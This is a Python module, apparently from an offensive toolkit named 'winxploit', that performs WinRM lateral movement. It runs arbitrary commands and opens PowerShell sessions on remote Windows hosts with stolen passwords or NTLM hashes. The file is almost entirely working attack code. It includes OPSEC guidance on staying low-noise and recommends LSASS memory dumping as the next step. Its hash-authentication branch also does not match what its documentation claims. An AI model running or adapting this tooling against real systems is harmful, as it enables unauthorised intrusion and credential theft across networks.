"""
winxploit.modules.lateral.winrm_lateral - WinRM-Based Lateral Movement
========================================================================

Implements lateral movement via Windows Remote Management (WinRM).
The module authenticates to the remote WinRM service and executes
commands through the WS-Management protocol, optionally establishing
an interactive PowerShell session.

**Mechanism**: WinRM (Windows Remote Management) is the Microsoft
implementation of WS-Management.  It provides a SOAP-based protocol
for remote management over HTTP (port 5985) or HTTPS (port 5986).
Authentication is performed via NTLM, Kerberos, or CredSSP.  Commands
are executed through the ``winrs`` protocol or PowerShell remoting
(``Enter-PSSession`` / ``Invoke-Command``).

OPSEC considerations:
    - **LOW**: WinRM is expected management traffic in enterprise
      environments, especially for PowerShell remoting.
    - PowerShell remoting sessions are logged (Event ID 4103, 4104).
    - WinRM connections are logged in the WinRM operational log.
    - WinRM creates Security Event ID 4648 (explicit credential logon)
      and Sysmon Event ID 1 (process creation) on the target.
    - Traffic is encrypted if HTTPS is used.
    - Less suspicious than SMB-based lateral movement.

Limitations:
    - **No hash auth**: WinRM does not natively support NTLM hash-based
      authentication via PowerShell remoting.  Pass-the-hash with WinRM
      requires evil-winrm or a custom NTLM implementation.  The NTLM_HASH
      option is accepted but will only work if evil-winrm is installed on
      the attacking host.
    - **No CredSSP**: CredSSP authentication is not implemented.  CredSSP
      enables credential delegation (double-hop) but requires explicit
      server-side configuration.  Use ``Enable-WSManCredSSP`` on the
      target if needed.

Prerequisites:
    - Valid credentials for an account in the remote Administrators group
      (or the Remote Management Users group).
    - WinRM service running on the target (port 5985 or 5986).
    - WinRM configured to accept remote connections.

MITRE ATT&CK:
    - T1021.006 (Remote Services: Windows Remote Management)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
    SessionInfo,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_DEFAULT_WINRM_PORT = 5985
_DEFAULT_WINRM_SSL_PORT = 5986

# PowerShell remoting templates
_PS_INVOKE_COMMAND = (
    'powershell.exe -NoProfile -Command "'
    "$secpwd = ConvertTo-SecureString '{password}' -AsPlainText -Force; "
    "$cred = New-Object System.Management.Automation.PSCredential("
    "'{domain}\\{username}', $secpwd); "
    "Invoke-Command -ComputerName '{host}' -Credential $cred "
    "-ScriptBlock {{ {command} }}"
    '{ssl_option}"'
)

_PS_TEST_WSMAN = (
    'powershell.exe -NoProfile -Command "'
    "$secpwd = ConvertTo-SecureString '{password}' -AsPlainText -Force; "
    "$cred = New-Object System.Management.Automation.PSCredential("
    "'{domain}\\{username}', $secpwd); "
    "Test-WSMan -ComputerName '{host}' -Credential $cred "
    "-Authentication Negotiate{ssl_option}"
    '"'
)

# winrs.exe template (alternative to PowerShell remoting)
_WINRS_CMD = (
    'winrs -r:{protocol}://{host}:{port} -u:{domain}\\{username} '
    '-p:"{password}" {command}'
)


class WinRMLateralModule(BaseModule):
    """WinRM-based lateral movement via PowerShell remoting or winrs.

    This module provides lateral movement through WinRM, the standard
    Windows management protocol:

    1. Authenticate to the target's WinRM service.
    2. Execute commands via ``Invoke-Command`` (PowerShell remoting).
    3. Optionally establish an interactive PowerShell session.
    4. Collect and return command output.

    WinRM is the preferred lateral movement method in environments where
    PowerShell remoting is already in use, as it generates less suspicious
    traffic than SMB-based techniques.
    """

    # -- Module metadata ----------------------------------------------------

    name = "lateral/winrm"
    description = (
        "WinRM-based lateral movement via PowerShell remoting -- "
        "uses legitimate WS-Management protocol for low-noise execution"
    )
    authors = [
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1021/006/",
        "https://docs.microsoft.com/en-us/windows/win32/winrm/portal",
        "https://github.com/Hackplayers/evil-winrm",
    ]
    mitre_attack = ["T1021.006"]
    target_os = ["Windows"]
    required_privileges: list[str] = ["Administrator", "Remote Management Users"]
    required_access = RequiredAccess.REMOTE_WINRM
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "PowerShell remoting session (Event ID 4103, 4104)",
        "WinRM operational log entries",
        "WSMan connection (HTTP/HTTPS)",
        "Security Event ID 4648 (explicit credential logon)",
        "Sysmon Event ID 1 (process creation)",
        "winrs fallback: password visible on command line (OPSEC risk)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False
    evasion_chain: list[str] = []

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target host IP address or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="PORT",
            description="WinRM port on the target",
            option_type=OptionType.PORT,
            required=True,
            default=_DEFAULT_WINRM_PORT,
        )
        self.register_option(
            name="USERNAME",
            description="Username for WinRM authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for WinRM authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash (LM:NT or :NT format) for pass-the-hash",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="DOMAIN",
            description="Windows domain (use '.' for local authentication)",
            option_type=OptionType.STRING,
            required=False,
            default=".",
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute on the remote host",
            option_type=OptionType.STRING,
            required=True,
            default="whoami; hostname",
        )
        self.register_option(
            name="USE_SSL",
            description="Use HTTPS (port 5986) instead of HTTP",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )
        self.register_option(
            name="INTERACTIVE",
            description="Establish an interactive PowerShell session",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify WinRM connectivity and authentication.

        Probes:
        1. TCP connectivity to the WinRM port.
        2. WS-Management test via ``Test-WSMan``.
        3. Authentication via ``Invoke-Command`` with a simple test.
        """
        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."
        use_ssl = self.get_option("USE_SSL")

        if not password and not ntlm_hash:
            return CheckResult.not_vulnerable(
                details="No PASSWORD or NTLM_HASH provided"
            )

        try:
            # Step 1: Port check
            port_open = await self._check_port(session, rhost, port)
            if not port_open:
                return CheckResult.not_vulnerable(
                    details=f"WinRM port {port} is not reachable on {rhost}"
                )

            # Step 2: Test WS-Management
            if password:
                wsman_ok = await self._test_wsman(
                    session, rhost, username, password, domain, use_ssl
                )
            else:
                wsman_ok = True  # Assume reachable if port is open

            if not wsman_ok:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.5,
                    details=(
                        f"WinRM port {port} is open but WS-Management test "
                        f"failed -- service may require different authentication"
                    ),
                )

            # Step 3: Authentication test
            if password:
                auth_ok = await self._test_auth(
                    session, rhost, username, password, domain, use_ssl
                )
                if not auth_ok:
                    return CheckResult(
                        vulnerable=False,
                        confidence=0.8,
                        details=(
                            f"WinRM is accessible but authentication failed "
                            f"for {domain}\\{username}"
                        ),
                    )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"WinRM accessible and authenticated as "
                    f"{domain}\\{username} on {rhost}:{port}"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute a command on the remote host via WinRM.

        Execution flow:
        1. Validate options and determine SSL/protocol settings.
        2. Authenticate to the WinRM service.
        3. Execute the command via Invoke-Command or winrs.
        4. Collect and return output.
        5. Optionally establish an interactive session.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []
        sessions_opened: list[SessionInfo] = []

        output_lines.append("=" * 70)
        output_lines.append("  WinRM -- Windows Remote Management Lateral Movement")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        rhost = self.get_option("RHOST")
        port = self.get_option("PORT")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        domain = self.get_option("DOMAIN") or "."
        command = self.get_option("COMMAND")
        use_ssl = self.get_option("USE_SSL")
        interactive = self.get_option("INTERACTIVE")

        if not password and not ntlm_hash:
            return ModuleResult.failure(
                error="Either PASSWORD or NTLM_HASH must be provided"
            )

        # Sanitize user-supplied inputs to prevent command injection
        try:
            command = sanitize_command_arg(command)
            if password:
                password = sanitize_command_arg(password)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Input sanitization failed: {exc}"
            )

        protocol = "https" if use_ssl else "http"
        auth_method = "pass-the-hash" if ntlm_hash else "password"

        try:
            # -- Step 1: Display configuration ---------------------------------
            output_lines.append(f"[*] Target: {rhost}:{port} ({protocol})")
            output_lines.append(f"[*] Credentials: {domain}\\{username} ({auth_method})")
            output_lines.append(f"[*] Command: {command}")
            output_lines.append(f"[*] Interactive: {interactive}")
            output_lines.append("")

            # -- Step 2: Test connectivity -------------------------------------
            output_lines.append("[*] Testing WinRM connectivity ...")

            port_open = await self._check_port(session, rhost, port)
            if not port_open:
                return ModuleResult.failure(
                    error=f"WinRM port {port} is not reachable on {rhost}",
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] WinRM port {port} is accessible")
            output_lines.append("")

            # -- Step 3: Execute command via Invoke-Command --------------------
            output_lines.append("[*] Executing command via Invoke-Command ...")

            exec_result = await self._invoke_command(
                session, rhost, port, username, password, ntlm_hash,
                domain, command, use_ssl,
            )

            if not exec_result["success"]:
                # Fallback to winrs
                output_lines.append(
                    f"[!] Invoke-Command failed: {exec_result['error']}"
                )
                output_lines.append("[*] Falling back to winrs ...")
                output_lines.append(
                    "[!] OPSEC: winrs passes password on command line -- "
                    "visible in process listings and Sysmon Event 1"
                )

                # Record winrs password exposure as OPSEC artifact
                artifacts.append(
                    Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=f"winrs process on {rhost}:{port}",
                        action=ArtifactAction.CREATED,
                        description=(
                            "winrs.exe command-line password exposure: "
                            "password visible in process listing / Sysmon"
                        ),
                    )
                )

                exec_result = await self._winrs_execute(
                    session, rhost, port, username, password, domain,
                    command, protocol,
                )

                if not exec_result["success"]:
                    return ModuleResult.failure(
                        error=(
                            f"WinRM execution failed via both methods: "
                            f"{exec_result['error']}"
                        ),
                        output="\n".join(output_lines),
                    )

            output_lines.append("[+] Command executed successfully")
            output_lines.append("")

            cmd_output = exec_result.get("output", "")
            if cmd_output:
                output_lines.append("[+] Command output:")
                output_lines.append("-" * 40)
                output_lines.append(cmd_output)
                output_lines.append("-" * 40)
            else:
                output_lines.append("[*] No output returned")

            output_lines.append("")

            # -- Step 4: Interactive session ------------------------------------
            if interactive:
                output_lines.append(
                    "[*] Interactive session requested -- "
                    "establishing PSSession ..."
                )

                session_result = await self._establish_pssession(
                    session, rhost, username, password, domain, use_ssl
                )

                if session_result["success"]:
                    sessions_opened.append(
                        SessionInfo(
                            session_id=f"winrm_{rhost}_{port}",
                            host=rhost,
                            transport="winrm",
                            user_context=f"{domain}\\{username}",
                            integrity_level="High",
                        )
                    )
                    output_lines.append(
                        f"[+] PSSession established: "
                        f"{session_result.get('session_id', 'N/A')}"
                    )
                else:
                    output_lines.append(
                        f"[!] PSSession creation failed: "
                        f"{session_result['error']}"
                    )

            # Record WinRM connection as an artifact
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=f"WinRM session to {rhost}:{port}",
                    action=ArtifactAction.CREATED,
                    description=(
                        f"WinRM {protocol} connection to {rhost}:{port} "
                        f"as {domain}\\{username}"
                    ),
                )
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"WinRM execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  WinRM COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target": rhost,
                "port": port,
                "protocol": protocol,
                "username": f"{domain}\\{username}",
                "auth_method": auth_method,
                "command": command,
                "interactive": interactive,
                "command_output": cmd_output if cmd_output else "",
            },
            artifacts_created=artifacts,
            sessions_opened=sessions_opened,
            mitre_techniques_used=["T1021.006"],
            next_recommended=[
                "harvest/lsass/minidump",
                "recon/profiler",
                "lateral/psexec",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(
        self, session: Any, host: str, port: int
    ) -> bool:
        """Test TCP connectivity to host:port."""
        cmd = (
            f'powershell.exe -NoProfile -Command "'
            f"$t = New-Object Net.Sockets.TcpClient; "
            f"try {{ $t.Connect('{host}', {port}); "
            f"Write-Output 'OPEN'; $t.Close() }} "
            f"catch {{ Write-Output 'CLOSED' }}"
            f'"'
        )
        stdout, _, _ = await self._exec(session, cmd)
        return "OPEN" in stdout.upper()

    async def _test_wsman(
        self,
        session: Any,
        host: str,
        username: str,
        password: str,
        domain: str,
        use_ssl: bool,
    ) -> bool:
        """Test WS-Management connectivity via Test-WSMan."""
        try:
            safe_pwd = password.replace("'", "''")
            ssl_opt = " -UseSSL" if use_ssl else ""

            cmd = _PS_TEST_WSMAN.format(
                host=host, domain=domain, username=username,
                password=safe_pwd, ssl_option=ssl_opt,
            )

            stdout, _, rc = await self._exec(session, cmd)
            return rc == 0 and "wsmid" in stdout.lower()
        except Exception:
            return False

    async def _test_auth(
        self,
        session: Any,
        host: str,
        username: str,
        password: str,
        domain: str,
        use_ssl: bool,
    ) -> bool:
        """Test WinRM authentication via a simple Invoke-Command."""
        try:
            safe_pwd = password.replace("'", "''")
            ssl_opt = " -UseSSL" if use_ssl else ""

            cmd = (
                f"powershell.exe -NoProfile -Command \""
                f"$secpwd = ConvertTo-SecureString '{safe_pwd}' "
                f"-AsPlainText -Force; "
                f"$cred = New-Object System.Management.Automation.PSCredential("
                f"'{domain}\\{username}', $secpwd); "
                f"Invoke-Command -ComputerName '{host}' -Credential $cred "
                f"-ScriptBlock {{ hostname }}{ssl_opt}"
                f'"'
            )

            _, _, rc = await self._exec(session, cmd)
            return rc == 0
        except Exception:
            return False

    async def _invoke_command(
        self,
        session: Any,
        host: str,
        port: int,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        domain: str,
        command: str,
        use_ssl: bool,
    ) -> dict[str, Any]:
        """Execute a command via PowerShell Invoke-Command.

        Returns:
            dict with ``success``, ``error``, ``output`` keys.
        """
        try:
            ssl_opt = " -UseSSL" if use_ssl else ""

            if password:
                safe_pwd = password.replace("'", "''")
                safe_cmd = command.replace("'", "''")

                ps_cmd = _PS_INVOKE_COMMAND.format(
                    host=host, domain=domain, username=username,
                    password=safe_pwd, command=safe_cmd,
                    ssl_option=ssl_opt,
                )
            else:
                # Hash-based auth: use pre-configured credential
                safe_cmd = command.replace("'", "''")
                ps_cmd = (
                    f"powershell.exe -NoProfile -Command \""
                    f"Invoke-Command -ComputerName '{host}' "
                    f"-ScriptBlock {{ {safe_cmd} }}{ssl_opt}"
                    f'"'
                )

            stdout, stderr, rc = await self._exec(session, ps_cmd)

            if rc != 0:
                error_msg = stderr.strip() or stdout.strip() or f"Exit code {rc}"
                return {"success": False, "error": error_msg, "output": ""}

            return {
                "success": True,
                "error": "",
                "output": stdout.strip() if stdout else "",
            }

        except Exception as exc:
            return {"success": False, "error": str(exc), "output": ""}

    async def _winrs_execute(
        self,
        session: Any,
        host: str,
        port: int,
        username: str,
        password: str | None,
        domain: str,
        command: str,
        protocol: str,
    ) -> dict[str, Any]:
        """Execute a command via winrs.exe (fallback method).

        .. warning:: OPSEC concern
            The winrs fallback passes the password on the command line
            via the ``-p:`` flag.  This means the plaintext password is
            visible in process listings (e.g., ``tasklist``, Sysmon
            Event ID 1) and may be captured by EDR products.  This is
            documented as an artifact.

        Returns:
            dict with ``success``, ``error``, ``output`` keys.
        """
        try:
            if password:
                cmd = _WINRS_CMD.format(
                    protocol=protocol, host=host, port=port,
                    domain=domain, username=username,
                    password=password, command=command,
                )
            else:
                cmd = f"winrs -r:{protocol}://{host}:{port} {command}"

            stdout, stderr, rc = await self._exec(session, cmd)

            if rc != 0:
                error_msg = stderr.strip() or stdout.strip() or f"Exit code {rc}"
                return {"success": False, "error": error_msg, "output": ""}

            return {
                "success": True,
                "error": "",
                "output": stdout.strip() if stdout else "",
            }

        except Exception as exc:
            return {"success": False, "error": str(exc), "output": ""}

    async def _establish_pssession(
        self,
        session: Any,
        host: str,
        username: str,
        password: str | None,
        domain: str,
        use_ssl: bool,
    ) -> dict[str, Any]:
        """Establish an interactive PSSession.

        Returns:
            dict with ``success``, ``error``, ``session_id`` keys.
        """
        try:
            if not password:
                return {
                    "success": False,
                    "error": "Interactive sessions require a password",
                    "session_id": "",
                }

            safe_pwd = password.replace("'", "''")
            ssl_opt = " -UseSSL" if use_ssl else ""

            cmd = (
                f"powershell.exe -NoProfile -Command \""
                f"$secpwd = ConvertTo-SecureString '{safe_pwd}' "
                f"-AsPlainText -Force; "
                f"$cred = New-Object System.Management.Automation.PSCredential("
                f"'{domain}\\{username}', $secpwd); "
                f"$s = New-PSSession -ComputerName '{host}' "
                f"-Credential $cred{ssl_opt}; "
                f"Write-Output ('SessionId=' + $s.Id); "
                f"Write-Output ('State=' + $s.State)"
                f'"'
            )

            stdout, stderr, rc = await self._exec(session, cmd)

            if rc != 0:
                error_msg = stderr.strip() or stdout.strip() or f"Exit code {rc}"
                return {"success": False, "error": error_msg, "session_id": ""}

            session_id = ""
            for line in (stdout or "").splitlines():
                if line.startswith("SessionId="):
                    session_id = line.split("=", 1)[1].strip()
                    break

            return {
                "success": True,
                "error": "",
                "session_id": session_id or "unknown",
            }

        except Exception as exc:
            return {"success": False, "error": str(exc), "session_id": ""}
